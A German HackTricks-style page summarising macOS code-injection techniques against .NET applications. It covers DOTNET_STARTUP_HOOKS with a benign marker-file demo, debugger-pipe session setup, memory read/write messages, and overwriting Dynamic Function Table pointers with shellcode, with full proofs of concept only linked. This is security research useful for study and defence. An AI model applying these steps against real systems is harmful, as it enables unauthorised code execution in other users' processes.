# <span class="translation-source-anchor" id="macos-net-applications-injection"></span>macOS-Injektion in .NET-Anwendungen

{{#include ../../../banners/hacktricks-training.md}}

**Dies ist eine Zusammenfassung des Beitrags [https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/). Weitere Einzelheiten finden Sie dort!**<sup>[[1]](#references)</sup>

## `DOTNET_STARTUP_HOOKS`

.NET Core 3.0 und höher unterstützen die Umgebungsvariable `DOTNET_STARTUP_HOOKS`. Jeder Pfad muss auf eine verwaltete Assembly verweisen, die einen globalen Typ `StartupHook` mit einer Methode `public static void Initialize()` enthält. Der Host lädt die Assemblys und ruft ihre Initialisierungsmethoden synchron vor dem `Main`-Einstiegspunkt der Anwendung auf. Dadurch entsteht mit Kontrolle über die Umgebung und einer lesbaren DLL eine direkte Möglichkeit zur Codeausführung vor dem Start.<sup>[[2]](#references)</sup>

```csharp
// StartupHook.cs — compile as a class-library assembly.
using System.IO;

internal class StartupHook
{
    public static void Initialize()
    {
        File.WriteAllText("/tmp/dotnet-startup-hook-executed", "executed\n");
    }
}
```

```bash
dotnet new classlib -n StartupHookPayload -f net8.0
cp StartupHook.cs StartupHookPayload/Class1.cs
dotnet build StartupHookPayload -c Release

DOTNET_STARTUP_HOOKS="$PWD/StartupHookPayload/bin/Release/net8.0/StartupHookPayload.dll" \
  dotnet /path/to/TargetApplication.dll
```

Die Hook-Assembly muss mit der Laufzeitumgebung und den Abhängigkeiten der Anwendung kompatibel sein. Relative Pfade mit Verzeichnistrennzeichen werden abgelehnt. Verwenden Sie einen absoluten Pfad oder einen Assemblynamen, der im Standard-Ladekontext aufgelöst werden kann. In getrimmten Anwendungen sind Startup-Hooks standardmäßig deaktiviert. Benutzerdefinierte native Hosts können Laufzeiteigenschaften direkt bereitstellen, anstatt sie aus der Umgebung zu übernehmen.<sup>[[2]](#references)</sup>

Defensive Startprogramme sollten `DOTNET_STARTUP_HOOKS` löschen, nicht vertrauenswürdige Schreibzugriffe auf Anwendungs- und gemeinsam genutzte Assemblypfade verhindern und eigenständige sowie getrimmte Bereitstellungen separat testen.

## .NET Core-Debugging <a href="#net-core-debugging" id="net-core-debugging"></a>

### <span class="translation-source-anchor" id="establishing-a-debugging-session"></span>**Einrichten einer Debugsitzung** <a href="#net-core-debugging" id="net-core-debugging"></a>

Die Kommunikation zwischen Debugger und zu debuggendem Prozess in .NET wird von [**dbgtransportsession.cpp**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp) verwaltet. Diese Komponente richtet für jeden .NET-Prozess zwei benannte Pipes ein, wie in [dbgtransportsession.cpp#L127](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L127) zu sehen ist, die über [twowaypipe.cpp#L27](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/debug-pal/unix/twowaypipe.cpp#L27) gestartet werden. Diese Pipes tragen die Suffixe **`-in`** und **`-out`**.

Im Verzeichnis **`$TMPDIR`** des Benutzers findet man für das Debugging von .NET-Anwendungen verfügbare FIFOs.

[**DbgTransportSession::TransportWorker**](https://github.com/dotnet/runtime/blob/0633ecfb79a3b2f1e4c098d1dd0166bc1ae41739/src/coreclr/debug/shared/dbgtransportsession.cpp#L1259) ist für die Verwaltung der Kommunikation mit einem Debugger zuständig. Um eine neue Debugsitzung zu starten, muss ein Debugger eine Nachricht über die Pipe `out` senden, die mit einer `MessageHeader`-Struktur beginnt, wie im .NET-Quellcode beschrieben:

```c
struct MessageHeader {
    MessageType   m_eType;        // Message type
    DWORD         m_cbDataBlock;  // Size of following data block (can be zero)
    DWORD         m_dwId;         // Message ID from sender
    DWORD         m_dwReplyId;    // Reply-to Message ID
    DWORD         m_dwLastSeenId; // Last seen Message ID by sender
    DWORD         m_dwReserved;   // Reserved for future (initialize to zero)
        union {
            struct {
                DWORD         m_dwMajorVersion;   // Requested/accepted protocol version
                DWORD         m_dwMinorVersion;
            } VersionInfo;
          ...
        } TypeSpecificData;
    BYTE          m_sMustBeZero[8];
}
```

Um eine neue Sitzung anzufordern, wird diese Struktur wie folgt befüllt: Der Nachrichtentyp wird auf `MT_SessionRequest` und die Protokollversion auf die aktuelle Version gesetzt:

```c
static const DWORD kCurrentMajorVersion = 2;
static const DWORD kCurrentMinorVersion = 0;

// Configure the message type and version
sSendHeader.m_eType = MT_SessionRequest;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMajorVersion = kCurrentMajorVersion;
sSendHeader.TypeSpecificData.VersionInfo.m_dwMinorVersion = kCurrentMinorVersion;
sSendHeader.m_cbDataBlock = sizeof(SessionRequestData);
```

Dieser Header wird anschließend mit dem Systemaufruf `write` an das Ziel gesendet, gefolgt von der Struktur `sessionRequestData`, die eine GUID für die Sitzung enthält:

```c
write(wr, &sSendHeader, sizeof(MessageHeader));
memset(&sDataBlock.m_sSessionID, 9, sizeof(SessionRequestData));
write(wr, &sDataBlock, sizeof(SessionRequestData));
```

Ein Lesevorgang an der Pipe `out` bestätigt, ob der Aufbau der Debugsitzung erfolgreich war:

```c
read(rd, &sReceiveHeader, sizeof(MessageHeader));
```

## <span class="translation-source-anchor" id="reading-memory"></span>Speicher lesen

Sobald eine Debugsitzung eingerichtet ist, lässt sich der Speicher mit dem Nachrichtentyp [`MT_ReadMemory`](https://github.com/dotnet/runtime/blob/f3a45a91441cf938765bafc795cbf4885cad8800/src/coreclr/src/debug/shared/dbgtransportsession.cpp#L1896) auslesen. Die Funktion readMemory ist ausführlich beschrieben; sie führt die erforderlichen Schritte zum Senden einer Leseanforderung und zum Abrufen der Antwort aus:

```c
bool readMemory(void *addr, int len, unsigned char **output) {
// Allocation and initialization
...
// Write header and read response
...
// Read the memory from the debuggee
...
return true;
}
```

Der vollständige Proof of Concept (POC) ist [hier](https://gist.github.com/xpn/95eefc14918998853f6e0ab48d9f7b0b) verfügbar.

## <span class="translation-source-anchor" id="writing-memory"></span>Speicher beschreiben

Ebenso lässt sich Speicher mithilfe der Funktion `writeMemory` beschreiben. Dazu wird der Nachrichtentyp auf `MT_WriteMemory` gesetzt, die Adresse und Länge der Daten werden angegeben und anschließend werden die Daten gesendet:

```c
bool writeMemory(void *addr, int len, unsigned char *input) {
// Increment IDs, set message type, and specify memory location
...
// Write header and data, then read the response
...
// Confirm memory write was successful
...
return true;
}
```

Der zugehörige POC ist [hier](https://gist.github.com/xpn/7c3040a7398808747e158a25745380a5) verfügbar.

## .NET-Core-Codeausführung <a href="#net-core-code-execution" id="net-core-code-execution"></a>

Um Code auszuführen, muss ein Speicherbereich mit rwx-Berechtigungen gefunden werden. Dies ist mit vmmap -pages möglich:

```bash
vmmap -pages [pid]
vmmap -pages 35829 | grep "rwx/rwx"
```

Es muss eine Stelle gefunden werden, an der ein Funktionszeiger überschrieben werden kann. In .NET Core ist dies durch Anvisieren der **Dynamic Function Table (DFT)** möglich. Diese Tabelle, die in [`jithelpers.h`](https://github.com/dotnet/runtime/blob/6072e4d3a7a2a1493f514cdf4be75a3d56580e84/src/coreclr/src/inc/jithelpers.h) beschrieben ist, wird von der Laufzeitumgebung für JIT-Kompilierungshilfsfunktionen verwendet.

Auf x64-Systemen kann durch Signatursuche eine Referenz auf das Symbol `_hlpDynamicFuncTable` in `libcorclr.dll` gefunden werden.

Die Debuggerfunktion `MT_GetDCB` liefert nützliche Informationen, darunter die Adresse einer Hilfsfunktion, `m_helperRemoteStartAddr`, die den Speicherort von `libcorclr.dll` im Prozessspeicher angibt. Mithilfe dieser Adresse wird die Suche nach der DFT gestartet und ein Funktionszeiger mit der Adresse des Shellcodes überschrieben.

Der vollständige POC-Code für die Injektion in PowerShell ist [hier](https://gist.github.com/xpn/b427998c8b3924ab1d63c89d273734b6) verfügbar.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Adam Chester (xpnsec) – macOS-Injektion über Frameworks von Drittanbietern](https://blog.xpnsec.com/macos-injection-via-third-party-frameworks/)
- [2] [Entwurf des Start-Hooks für den .NET-Laufzeit-Host](https://github.com/dotnet/runtime/blob/main/docs/design/features/host-startup-hook.md)

{{#include ../../../banners/hacktricks-training.md}}
